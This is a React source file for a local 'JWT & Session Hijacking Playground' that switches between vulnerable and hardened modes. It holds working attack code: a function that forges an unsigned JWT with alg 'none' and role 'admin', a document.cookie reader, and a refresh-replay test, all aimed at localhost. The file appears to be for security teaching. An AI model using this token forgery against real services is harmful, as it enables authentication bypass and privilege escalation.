import { useState } from 'react';
import './App.css';

const API_BASE = 'http://localhost:5000';

function decodeJwtPart(part) {
  try {
    const normalized = part.replace(/-/g, '+').replace(/_/g, '/');
    const padded = normalized.padEnd(normalized.length + ((4 - (normalized.length % 4)) % 4), '=');
    return JSON.parse(atob(padded));
  } catch {
    return { raw: part };
  }
}

function encodeBase64Url(obj) {
  const json = JSON.stringify(obj);
  return btoa(json).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
}

export default function App() {
  const [mode, setMode] = useState('vulnerable');
  const [username, setUsername] = useState('student');
  const [token, setToken] = useState('');
  const [profileOutput, setProfileOutput] = useState(null);
  const [cookieReadout, setCookieReadout] = useState('');
  const [logs, setLogs] = useState([]);

  const addLog = (action, status, detail) => {
    const entry = {
      id: `${Date.now()}-${Math.random().toString(36).slice(2, 7)}`,
      time: new Date().toLocaleTimeString(),
      action,
      status,
      detail,
    };
    setLogs((prev) => [entry, ...prev]);
  };

  const handleLogin = async () => {
    try {
      const res = await fetch(`${API_BASE}/api/login`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        credentials: 'include',
        body: JSON.stringify({ username, mode }),
      });
      const data = await res.json();
      const issuedToken = data.token || data.accessToken || '';
      setToken(issuedToken);
      setProfileOutput(data);
      addLog('POST /api/login', res.status, data.message || JSON.stringify(data));
    } catch (err) {
      addLog('POST /api/login', 'ERR', err.message);
    }
  };

  const callProfile = async (overrideToken = token) => {
    try {
      const headers = { 'x-mode': mode };
      if (overrideToken) {
        headers.Authorization = `Bearer ${overrideToken}`;
      }
      const res = await fetch(`${API_BASE}/api/profile`, {
        method: 'GET',
        headers,
        credentials: 'include',
      });
      const data = await res.json();
      setProfileOutput(data);
      addLog('GET /api/profile', res.status, data.access || data.error || JSON.stringify(data));
    } catch (err) {
      addLog('GET /api/profile', 'ERR', err.message);
    }
  };

  const attackAlgNone = async () => {
    if (!token) {
      addLog('Attack: alg: none Forge', 'SKIP', 'Click 1. Login first to get a base token');
      return;
    }
    const parts = token.split('.');
    const existingPayload = parts[1] ? decodeJwtPart(parts[1]) : { sub: username };
    const forgedHeader = encodeBase64Url({ alg: 'none', typ: 'JWT' });
    const forgedPayload = encodeBase64Url({ ...existingPayload, role: 'admin' });
    const forgedToken = `${forgedHeader}.${forgedPayload}.`;

    setToken(forgedToken);
    addLog('Attack: alg: none Forge', 'FORGED', 'Set header alg="none" and payload role="admin"');
    await callProfile(forgedToken);
  };

  const attackReadCookies = () => {
    const visible = document.cookie || '(empty / not accessible via JS)';
    setCookieReadout(visible);
    addLog('Attack: document.cookie', 'READ', visible);
  };

  const testRefresh = async () => {
    try {
      const res = await fetch(`${API_BASE}/api/refresh`, {
        method: 'POST',
        credentials: 'include',
      });
      const data = await res.json();
      if (data.accessToken) {
        setToken(data.accessToken);
      }
      setProfileOutput(data);
      addLog('POST /api/refresh', res.status, data.message || data.error || JSON.stringify(data));
    } catch (err) {
      addLog('POST /api/refresh', 'ERR', err.message);
    }
  };

  const jwtParts = token ? token.split('.') : [];
  const decodedHeader = jwtParts[0] ? decodeJwtPart(jwtParts[0]) : null;
  const decodedPayload = jwtParts[1] ? decodeJwtPart(jwtParts[1]) : null;

  return (
    <div style={{ maxWidth: 960, margin: '24px auto', padding: '0 16px', fontFamily: 'system-ui, sans-serif' }}>
      <header style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', gap: 12, flexWrap: 'wrap' }}>
        <div>
          <h1 style={{ margin: 0 }}>JWT &amp; Session Hijacking Playground</h1>
          <p style={{ margin: '4px 0 0', opacity: 0.75 }}>Frontend: <code>localhost:5173</code> → Backend: <code>localhost:5000</code></p>
        </div>
        <button
          type="button"
          onClick={() => setMode((m) => (m === 'vulnerable' ? 'hardened' : 'vulnerable'))}
          style={{ padding: '8px 14px', fontWeight: 600, cursor: 'pointer' }}
        >
          Mode: {mode.toUpperCase()} (Click to Switch)
        </button>
      </header>

      <section style={{ display: 'flex', gap: 8, flexWrap: 'wrap', marginTop: 18 }}>
        <input
          type="text"
          value={username}
          onChange={(e) => setUsername(e.target.value)}
          placeholder="username"
          style={{ padding: '8px 10px' }}
        />
        <button type="button" onClick={handleLogin}>1. Login</button>
        <button type="button" onClick={() => callProfile()}>2. Call /api/profile</button>
        <button type="button" onClick={attackAlgNone}>Attack: alg: none Forge</button>
        <button type="button" onClick={attackReadCookies}>Attack: Read document.cookie</button>
        <button type="button" onClick={testRefresh}>Test Refresh / Replay</button>
      </section>

      {cookieReadout && (
        <p style={{ marginTop: 12 }}>
          <strong>document.cookie output:</strong> <code>{cookieReadout}</code>
        </p>
      )}

      <section style={{ display: 'grid', gridTemplateColumns: 'repeat(auto-fit, minmax(280px, 1fr))', gap: 16, marginTop: 20 }}>
        <div style={{ border: '1px solid #ccc', borderRadius: 8, padding: 12 }}>
          <h2 style={{ marginTop: 0, fontSize: 18 }}>JWT Inspector</h2>
          <textarea
            rows={4}
            value={token}
            onChange={(e) => setToken(e.target.value)}
            placeholder="JWT token appears here after login..."
            style={{ width: '100%', boxSizing: 'border-box', fontFamily: 'monospace' }}
          />
          <p style={{ marginBottom: 4 }}><strong>Header:</strong></p>
          <pre style={{ margin: 0, overflowX: 'auto' }}>{decodedHeader ? JSON.stringify(decodedHeader, null, 2) : 'None'}</pre>
          <p style={{ marginBottom: 4 }}><strong>Payload:</strong></p>
          <pre style={{ margin: 0, overflowX: 'auto' }}>{decodedPayload ? JSON.stringify(decodedPayload, null, 2) : 'None'}</pre>
        </div>

        <div style={{ border: '1px solid #ccc', borderRadius: 8, padding: 12 }}>
          <h2 style={{ marginTop: 0, fontSize: 18 }}>Last API Response</h2>
          <pre style={{ margin: 0, overflowX: 'auto' }}>
            {profileOutput ? JSON.stringify(profileOutput, null, 2) : 'No response yet. Click 1. Login first.'}
          </pre>
        </div>
      </section>

      <section style={{ border: '1px solid #ccc', borderRadius: 8, padding: 12, marginTop: 20 }}>
        <h2 style={{ marginTop: 0, fontSize: 18 }}>Live Trace Log</h2>
        {logs.length === 0 ? (
          <p style={{ margin: 0, opacity: 0.75 }}>No requests logged yet.</p>
        ) : (
          <ul style={{ margin: 0, paddingLeft: 18 }}>
            {logs.map((item) => (
              <li key={item.id} style={{ marginBottom: 6 }}>
                <code>[{item.time}]</code> <strong>{item.action}</strong> → <code>{item.status}</code> — {item.detail}
              </li>
            ))}
          </ul>
        )}
      </section>
    </div>
  );
}